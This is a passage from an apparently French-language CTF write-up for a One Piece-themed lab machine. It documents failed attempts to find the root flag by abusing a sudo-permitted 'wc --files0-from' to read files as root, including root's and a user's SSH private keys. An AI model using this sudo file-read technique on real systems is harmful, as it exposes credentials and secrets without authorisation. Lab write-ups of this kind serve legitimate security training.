### 3. Recherche exhaustive du fichier flag (échecs)

Le fichier attendu (`root.txt`) n'existant pas à l'emplacement classique `/root/root.txt`, une série de chemins alternatifs a été testée. Toutes les tentatives suivantes ont retourné `cannot open ... for reading: No such file or directory` :

Variations autour de `/root/` :

```
sudo wc --files0-from /root/root.txt
sudo wc --files0-from /root/flag.txt
sudo wc --files0-from /root/Root.txt
sudo wc --files0-from /root/ROOT.txt
sudo wc --files0-from /root/.root.txt
sudo wc --files0-from /root/.flag.txt
sudo wc --files0-from /root/.secret
sudo wc --files0-from /root/.flag
```

**Résultat :** 
> ![Sudo WC](/screenshots/grandline_2/wc_failed_1.png)


Emplacements système alternatifs :

```
sudo wc --files0-from /flag.txt
sudo wc --files0-from /flag
sudo wc --files0-from /opt/root.txt
sudo wc --files0-from /var/root.txt
sudo wc --files0-from /var/www/root.txt
sudo wc --files0-from /var/www/flag.txt
sudo wc --files0-from /var/www/html/root.txt
sudo wc --files0-from /var/www/html/flag.txt
sudo wc --files0-from /var/www/html/templates/root.txt
sudo wc --files0-from /var/www/html/static/root.txt
sudo wc --files0-from /var/www/html/.git/root.txt
sudo wc --files0-from /srv/root.txt
sudo wc --files0-from /srv/flag.txt
sudo wc --files0-from /run/root.txt
sudo wc --files0-from /tmp/root.txt
```
**Résultat :** 
> ![Sudo WC](/screenshots/grandline_2/wc_failed_2.png)


Répertoire home de `luffy` :

```
sudo wc --files0-from /home/luffy/root.txt
sudo wc --files0-from /home/luffy/flag.txt
sudo wc --files0-from /home/luffy/.ssh/id_rsa
```
**Résultat :** 
> ![Sudo WC](/screenshots/grandline_2/wc_failed_3.png)

Noms autour de One Piece :

```
sudo wc --files0-from /root/nakamas.txt
sudo wc --files0-from /root/grandline.txt
sudo wc --files0-from /root/onepiece.txt
sudo wc --files0-from /root/pirate.txt
sudo wc --files0-from /root/poneglyph.txt
sudo wc --files0-from /root/wanted.txt
sudo wc --files0-from /root/luffy.txt
sudo wc --files0-from /root/zoro.txt
```
**Résultat :** 
> ![Sudo WC](/screenshots/grandline_2/wc_failed_4.png)

Clés SSH de `root` :

```
sudo wc --files0-from /root/.ssh/id_rsa
sudo wc --files0-from /root/.ssh/id_ed25519
sudo wc --files0-from /root/.ssh/authorized_keys
```
**Résultat :** 
> ![Sudo WC](/screenshots/grandline_2/wc_failed_5.png)

→ Aucune clé SSH présente pour `root`.